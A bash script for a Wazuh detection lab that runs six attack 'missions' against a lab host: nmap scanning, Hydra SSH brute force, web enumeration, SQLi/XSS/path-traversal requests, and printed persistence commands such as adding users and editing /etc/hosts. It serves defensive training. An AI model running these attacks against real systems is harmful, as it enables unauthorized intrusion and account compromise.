#!/usr/bin/env bash
#
# attacker-missions.sh
# -----------------------------------------------------------------------------
# The six "attacker" missions from the Wazuh detection lab, collected as one
# runnable script. Run it from the Kali attacker VM against the monitored base
# to generate the activity that the Wazuh SIEM is meant to detect.
#
# Companion walkthrough: labs/defensive/wazuh-detection-lab.md
#
# AUTHORIZED LAB USE ONLY.
# Run this only against a machine you own, in an isolated lab network. Port
# scanning, brute forcing and injection against systems you do not control is
# illegal in most jurisdictions. This script is for a self-contained learning
# environment and nothing else.
# -----------------------------------------------------------------------------

set -u

TARGET="${1:-192.168.122.25}"      # IP of the monitored base (override: ./attacker-missions.sh <ip>)
USER_LIST="/usr/share/wordlists/metasploit/unix_users.txt"
BAIT_USER="estagiario"             # the deliberately weak account on the base
WORDLIST="/tmp/senhas.txt"         # small password list for the targeted brute force

banner() { printf '\n\033[1;36m=== %s ===\033[0m\n' "$1"; }

require() {
  command -v "$1" >/dev/null 2>&1 || {
    echo "[!] Missing tool: $1 (install it before running this mission)"; return 1; }
}

mission1_recon() {           # Eyes on target — reconnaissance (T1046)
  banner "Mission 1 — reconnaissance (nmap)"
  require nmap || return
  sudo nmap -sS -sV -p- "$TARGET"
  echo "[i] A host-based SIEM like Wazuh does NOT see this scan — that is the point."
}

mission2_spray() {           # Knock on every door — untargeted SSH brute force (T1110.001)
  banner "Mission 2 — SSH brute force with a generic user list"
  require hydra || return
  hydra -L "$USER_LIST" -p teste123 "ssh://$TARGET" -t 4
}

mission3_targeted() {        # The right key — targeted brute force (T1110.001 + T1078)
  banner "Mission 3 — targeted brute force against the bait account"
  require hydra || return
  printf 'admin\n123456\npassword\nqwerty\nVerao2026\n' > "$WORDLIST"
  hydra -l "$BAIT_USER" -P "$WORDLIST" "ssh://$TARGET" -t 4 -V
  echo "[i] On success, log in and run: whoami; uname -a; cat /etc/passwd"
}

mission4_web_enum() {        # Treasure map — web enumeration (T1595.003)
  banner "Mission 4 — web directory enumeration (gobuster + nikto)"
  require gobuster && gobuster dir -u "http://$TARGET" -w /usr/share/wordlists/dirb/common.txt
  require nikto && nikto -h "http://$TARGET"
}

mission5_injection() {       # Poison in the URL — injection attempts (T1190)
  banner "Mission 5 — SQLi / XSS / path-traversal attempts"
  require curl || return
  curl -s "http://$TARGET/index.html?id=1' OR '1'='1"               >/dev/null && echo "[i] SQLi payload sent"
  curl -s "http://$TARGET/index.html?q=<script>alert(1)</script>"   >/dev/null && echo "[i] XSS payload sent"
  curl -s "http://$TARGET/../../../../etc/passwd"                   >/dev/null && echo "[i] path-traversal payload sent"
  echo "[i] The static page is not vulnerable, but the payloads still land in the access log."
}

mission6_persistence() {     # Stay for dinner — persistence attempt (T1548)
  banner "Mission 6 — persistence attempt (run INSIDE an SSH session as $BAIT_USER)"
  cat <<'EOF'
Run these on the base, in the bait-account SSH session. They should be REFUSED
("estagiario is not in the sudoers file") — the denied sudo calls are the point.

    sudo useradd -m suporte_ti
    echo "10.10.10.10 actualizacoes" | sudo tee -a /etc/hosts
EOF
}

usage() {
  cat <<EOF
Usage: $0 [target-ip] [mission]

  target-ip   IP of the monitored base (default: 192.168.122.25)
  mission     1|2|3|4|5|6|all   (default: all)

Examples:
  $0                      # all missions against the default target
  $0 10.0.0.5 all         # all missions against 10.0.0.5
  $0 10.0.0.5 3           # only mission 3

AUTHORIZED LAB USE ONLY.
EOF
}

main() {
  local mission="${2:-all}"
  echo "[*] Target: $TARGET   Mission: $mission"
  case "$mission" in
    1) mission1_recon ;;
    2) mission2_spray ;;
    3) mission3_targeted ;;
    4) mission4_web_enum ;;
    5) mission5_injection ;;
    6) mission6_persistence ;;
    all)
       mission1_recon; mission2_spray; mission3_targeted
       mission4_web_enum; mission5_injection; mission6_persistence ;;
    -h|--help|help) usage ;;
    *) echo "[!] Unknown mission: $mission"; usage; exit 1 ;;
  esac
  echo; echo "[*] Done. Review the detections in the Wazuh dashboard (Threat Hunting)."
}

main "$@"
